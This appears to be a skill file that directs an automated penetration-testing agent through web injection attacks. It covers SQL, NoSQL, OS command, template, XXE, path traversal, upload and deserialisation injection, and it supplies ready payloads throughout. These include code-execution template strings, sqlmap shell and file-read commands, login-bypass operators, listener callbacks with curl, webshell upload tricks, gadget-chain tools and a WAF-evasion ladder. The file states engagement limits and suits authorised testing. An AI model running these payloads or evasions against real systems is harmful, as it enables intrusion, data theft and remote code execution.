---
phase: "assess→exploit"
name: web-injection
description: "Invoke this skill when input controlled by the caller reaches a server-side interpreter: SQL/NoSQL, OS command, template engine, XML parser, filesystem path, file upload handling, or a serializer. It carries one rail per class — the signal that opens it, the decision table that picks the technique, the exact payload or command, and the artefact that proves it ran."
---

# Web injection rails

One skill, one rail per class, the same five beats on each: **fires → detect → decide → exploit → prove**.
Detection is a tool, not a hunch; proof is an artefact, not a verdict (see `operator-protocol`).

Adapted from upstream `s0ld13rr/pentestcode` `skills/web/{sqli,ssti,ssrf,xxe,lfi-traversal,upload-rce,deserialization}`
plus the `webapp` specialist prompt.

## Boundaries

- Prove on our own objects first; a stranger's row is read once, never written, never deleted.
- No `DROP`, no mass update, no table truncation, no `--risk 3` against production. State-changing
  payloads are the finding only when the class requires them, and then the smallest reversible one.
- Shells and webshells are dropped only where the programme's impact budget allows it, and removed
  after the proof unless removal itself is the risk.
- Every payload, request and response that proves a class is saved (traffic record or file) before
  the finding is written.

## The router

Read the observation, not the technology label:

| observation | class rail |
|---|---|
| DB error string, boolean differential, time delay, `ORDER BY` change | SQL injection |
| JSON/BSON operators echo, `$ne` bypass, auth bypass with `{"$gt":""}` | NoSQL injection |
| output of a shell builtin, `;`/`|`/`$()`/backtick differential, timing | OS command injection |
| arithmetic evaluated server-side (`{{7*7}}` → `49`) | SSTI |
| XML parser error, external entity expansion, `file://` | XXE |
| file bytes you should not read, `../` traversal normalisation | LFI / traversal |
| upload accepted, landing path known, handler executable | Upload → RCE |
| base64 `rO0AB`, `AC ED 00 05`, `O:8:"`, `__VIEWSTATE`, pickle opcodes | Deserialisation |
| `169.254.169.254` or internal host fetched by the server | SSRF (see `cloud-attack` for the credential ladder) |

---

## 1. SQL injection

**Fires.** A parameter reaches a query: `id`, `search`, `sort`, `filter`, a login form, a report
export. Any DB error string (`ORA-`, `SQLSTATE`, `syntax error at or near`), a boolean differential,
a time delay.

**Detect — tool first.** `sqlmap -u '<url>?id=1' --batch --level 3 --risk 2 --random-agent`, or for
a non-standard transport save the whole request and `sqlmap -r request.txt -p <param> --batch`.
Parse the output; do not eyeball it. A single manual probe (`'`, `' OR '1'='1' -- -`,
`1 AND SLEEP(5)`) is a *confirm poke*, never the detection method and never a hand-run sweep.

**Decide by what the server gives you.**
- Error visible → error/UNION. Column count with `ORDER BY N` until it breaks; find the reflected
  column; fingerprint (`@@version`, `version()`, `sqlite_version()`).
- No error, true≠false → boolean-blind. Careful: confirm the differential is the query's, not a WAF
  echo or a 200-on-everything app.
- No differential, timing moves → time-blind (`SLEEP`, `WAITFOR DELAY`, `pg_sleep`,
  `dbms_pipe.receive_message`). Use two different delays so a slow app cannot fake it.
- No in-band channel → OOB: `--dns-domain`, MySQL `LOAD_FILE(CONCAT('\\\\',...))`, MSSQL
  `xp_dirtree`.

**Exploit.** `--dbs` → `-D <db> --tables` → `--dump`. Then the privilege questions that turn
injection into impact: MySQL `FILE` → `--file-read=/etc/passwd`, `INTO OUTFILE` into the webroot;
MSSQL `sa` → `--os-shell` via `xp_cmdshell`; PostgreSQL superuser → `COPY ... TO PROGRAM`.

**Prove.** A row a benign query cannot return (canary or secret), a file read, or `id` from
`--os-shell`. "sqlmap says injectable" is a lead.

**Modern gaps worth trying.** JSON/GraphQL parameter targeting (`-p 'json.param'`), tamper scripts
by WAF family (`space2comment,versionedmorekeywords` for Cloudflare/Akamai/Imperva), boolean-only
with a long `--time-sec` when the WAF blocks UNION.

## 2. NoSQL injection

**Fires.** A JSON body or query parameter reaches Mongo/Elastic/Redis with the caller's object.
`$ne`, `$gt`, `$regex`, `$where` in a body; `param[$ne]=1` in a PHP-style query string.

**Detect.** Login bypass first: `{"user":{"$ne":null},"pass":{"$ne":null}}`, `{"user":"admin","pass":{"$regex":"^a"}}`.
A 200 with a session where a wrong password should be 401 is the signal.

**Decide.** Operator accepted → build a blind oracle with `$regex` over a character set, one
position at a time, and stop when the first 8 characters confirm. `$where` accepted → JavaScript
context, treat as command injection. Redis reached through an app → `CONFIG GET dir` first,
because write access is RCE.

**Prove.** Authenticated session as a user we did not have credentials for, or a document value
reconstructed from the oracle. Record the exact operator that worked.

## 3. OS command injection

**Fires.** A parameter reaches `system`, `exec`, `popen`, a shell, an image/PDF/ffmpeg converter,
a ping/traceroute tool, a CI job.

**Detect — timing and blind-first.** `; sleep 5`, `| sleep 5`, `$(sleep 5)`, `` `sleep 5` ``,
`& ping -c 5 127.0.0.1`, `${IFS}` when spaces are filtered. A delay that scales with the operand is
the oracle. Then OOB (`; curl http://<listener>/x`) if timing is noisy.

**Decide.** Output reflected → in-band; no output → blind with a file write or DNS/HTTP callback;
Windows → `&`, `&&`, `|`, `%COMSPEC%`, PowerShell download cradle only if it is the finding's
mechanism.

**Prove.** `id`/`whoami;/hostname` output, or a callback in our listener log with the target's own
address. Not "the response was delayed".

## 4. SSTI

**Fires.** Reflected input where a math payload is *computed*, not echoed: greeting/name fields,
invoice/PDF/e-mail generators, error pages, admin templates.

**Detect.** Polyglot ladder in one request: `${7*7}`, `{{7*7}}`, `<%= 7*7 %>`, `#{7*7}`,
`${{7*7}}`, `@(7*7)`. A computed `49` (or `7777777`) is the hit; a reflected `{{7*7}}` is XSS, not SSTI.

**Decide — engine fingerprint.**
- `{{7*7}}`=49 and `{{7*'7'}}`=`7777777` → Jinja2 or Twig.
- `${7*7}`=49 → Freemarker/Velocity/JSP EL.
- `#{7*7}` → Thymeleaf/ERB; `<%= 7*7 %>` → ERB/EJS; `${{7*7}}` errors, `{{7*7}}` works → Handlebars.

**Exploit.**
```
Jinja2  {{cycler.__init__.__globals__.os.popen('id').read()}}
        {{''.__class__.__mro__[1].__subclasses__()}}      # locate Popen when globals are filtered
Twig    {{['id']|filter('system')}}    {{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}
Freemarker <#assign x="freemarker.template.utility.Execute"?new()>${x("id")}
Velocity #set($e="e")...Runtime.getRuntime().exec("id")
ERB     <%= `id` %>     Smarty  {system('id')}
```
Sandboxed engine → the sandbox-escape gadgets for that engine version before calling it dead; a
WAF stripping `{{ }}` → `${}`, `#{}`, comment obfuscation.

**Prove.** Command output (`id`), or a read secret file. Then stabilise, and record the engine and
version.

## 5. XXE

**Fires.** Any XML ingestion: SOAP, SAML, DOCX/XLSX/SVG upload, RSS import, an `XML` content type,
an endpoint that parses XML into JSON.

**Detect.** In-band first — the classic external entity pointing at a file we can confirm, then at
our listener. If the parser is hardened in-band, try parameter entities, PHP `expect://`,
`php://filter`, UTF-16/UTF-7 encodings, and `XInclude` when the body is not the whole document.

**Decide.** File read → done (proof is the bytes). No echo (blind) → OOB DTD hosting a parameter
entity that exfiltrates over HTTP/DNS. SSRF through `SYSTEM http://169.254.169.254/...` when the
parser can reach the metadata service (hand off to `cloud-attack` for the credential ladder).

**Prove.** `/etc/passwd` bytes, a secret config, or an OOB hit whose payload embeds a value only the
target could supply.

## 6. LFI / path traversal

**Fires.** A path or template name is taken from input: `?page=`, `?file=`, `?lang=`, `?template=`,
download endpoints, image resizers, log viewers.

**Detect.** `../../../etc/passwd`, `....//....//`, encoded `%2e%2e%2f`, double-encoded,
absolute path, null-byte where a legacy runtime allows it. Distinguish traversal from a fixed
prefix (`/var/www/uploads/` + input): count the depth the response proves.

**Decide.** Read → extraction. Write → RCE (`/proc/self/environ`, session files, log poisoning,
`session.upload_progress`). Wrapper available (PHP) → `php://filter/convert.base64-encode/resource=`
to read source, `data://`/`expect://` for execution.

**Prove.** Bytes of a file we could not read (a config with a credential, a source file that
explains another bug), or code execution output.

## 7. Upload → RCE

**Fires.** Any sink where the caller controls filename, content type or bytes, and the store may be
web-served or interpreted.

**Detect.** Upload a benign file, locate where it lands (response URL, predictable `/uploads/<name>`,
fuzz the directory). Then probe the filter and *which layer* rejects: extension, MIME, magic bytes,
content scan, or a re-encode.

**Decide.**
- Extension blocklist → `.phtml`, `.php5`, `.phar`, `.pht`, double extension `shell.php.jpg`, case,
  trailing dot.
- MIME only → keep the handler extension, send `Content-Type: image/png`.
- Magic bytes → polyglot: `GIF89a;<?php ... ?>`, or embed in EXIF with `exiftool`.
- Writable server config → `.htaccess` `AddType application/x-httpd-php .jpg` then a `.jpg` shell.
- Archive import → zip-slip (`../../`) to write outside the upload root.
- SVG → stored XSS or XXE in the same file.

**Prove.** `id` from the uploaded handler, or a written file read back through another path. "Upload
returned 200" proves storage, not execution.

## 8. Deserialisation

**Fires.** Attacker-controlled blob that decodes to an object: cookies, hidden fields, `__VIEWSTATE`,
RMI/HTTP-invoker bodies, message-queue payloads, WebSocket binary frames.

**Detect — fingerprint the format before anything else.**
- base64 `rO0AB` / hex `AC ED 00 05` → Java `ObjectInputStream`.
- `O:8:"Class":` → PHP `unserialize()`.
- `__VIEWSTATE`, `AAEAAAD...` → .NET `BinaryFormatter`/`LosFormatter`.
- `\x80\x04`, `c__builtin__` → Python pickle; `_$$ND_FUNC$$_` → node-serialize.

**Decide.** Confirm deserialisation with a *benign* gadget first (Java `URLDNS` → our listener)
before hunting an RCE gadget, because it separates "the sink deserialises" from "the classpath has a
gadget". Then iterate gadgets against the actual libraries: `ysoserial` (CC1-7, Spring, Hibernate,
Jackson, CommonsBeanutils), `phpggc` (Laravel/Symfony/Monolog/Guzzle/Doctrine), `ysoserial.net`
(TypeConfuseDelegate, TextFormattingRunProperties), pickle `__reduce__`, node-serialize IIFE.

**Prove.** `id` output, or a callback that proves the gadget chain reached our listener. Log every
gadget attempted and its outcome as a fact — a re-spawned worker must not re-try a dead chain.

---

## Cross-class discipline

1. **One transport, many classes.** A JSON body, a header, a multipart field and a cookie are all
   injection points; a WAF that filters the obvious parameter rarely filters the header.
2. **Non-standard transports bite the tool, not the bug.** Next.js Server Actions (`Next-Action`,
   `text/x-component`), gRPC-web, GraphQL: one recon request to see the parameter react, then move
   the whole request into the tool (`sqlmap -r`, `tplmap -r`).
3. **WAF answers are not verdicts.** A 403 on one payload family says the WAF saw that family.
   Change encoding, change context, change transport, and record which families were blocked.
4. **Chain rather than close.** LFI + upload, SSRF + metadata, SQLi + file write, XXE + SSRF: each
   link alone may be Medium; the chain is what the report claims, with each link proven separately.
5. **Name the sink.** A finding that says "input reaches a query" is thinner than "the `sort`
   parameter of `GET /api/orders` reaches `ORDER BY` in PostgreSQL 15.3; `sort=(select 1)` returns a
   boolean differential, and `--dump` returned four rows of `users.email`".

## Edge WAF 403 — the bypass ladder before calling a parameter blocked

Classify the answer first: an edge block (Akamai/Fastly/Cloudflare short HTML page, ~0.2 s, no app
headers or Rails JSON) is **not** an app negative. A 422 JSON or 500 app error means the payload
reached the handler and usually needs a shape fix, not an evasion. Then walk these in order, one
request per step, logging each result:

1. **Find the matched token cheaply.** Send a bare `'` / `"` / `;` / `{{7*7}}` / `$ne` / `../`
   separately; try the same char inside a normal value, with a benign keyword, and as a numeric
   parameter. The edge often pins one classic signature; the app may still concatenate another field.
2. **Move transport.** Same value in query → JSON body → form-urlencoded → multipart → `text/html`
   `text/plain` body → header/cookie → path segment; swap JSON key nesting and arrays where a scalar
   is expected. Duplicate keys (`{"a":"ok","a":"payload"}`), parameter pollution (`a=ok&a=pay`),
   and Unicode-escaped JSON (`\u0027`, `\u003c`, `\u007b`) are different bytes to the WAF and the
   same string to the parser.
3. **Change the oracle, not the keyword.** Numeric-only tests need no quotes or braces: arithmetic,
   `ORDER BY n`, `LIMIT`, boolean/`1=1`, stacked/comment forms (`/**/`, `--`, `#`), DB-specific time
   without quote (`pg_sleep`, `sleep`, `WAITFOR`), and blind/OOB payloads via the engagement callback
   endpoint (never rely on a non-resolving domain). For SQLi automation use the saved request file
   (`sqlmap -r req.txt --tamper=space2comment,charencode,randomcase,between --technique=BT --level=2 --risk=2`)
   bounded and paced; record the tamper script that changed behaviour.
4. **Try another field and second order.** A WAF frequently screens one parameter name, form field
   or query string: repeat once in the sibling parameter, header, filename, stored field, then
   trigger the read/export/admin/notification that consumes it. Record the stored marker and the
   consuming request separately.
5. **Close truthfully.** `ruled_out` needs at least baseline + two distinct oracle families that
   reached the app without a differential. If only the edge blocked every family tried, record
   `blocked`/`needs_follow_up` with the exact payloads and the untried family named — never call it
   clean after one canonical sweep.

## Completion self-check

- [ ] Every class opened here is either proven with its artefact, or recorded as a negative with the
      payload family that was blocked and the request that shows it.
- [ ] The identity that produced the result is recorded (`actor`), and the technique by name.
- [ ] No payload was left behind that changes state, and every dropped file/shell is accounted for.
- [ ] A canary or secret from the target is in the evidence, not a scanner verdict.
- [ ] The read-back happened through the same channel (a written shell actually executes).
- [ ] Anything that would need a destructive payload was recorded as a limit, not attempted.
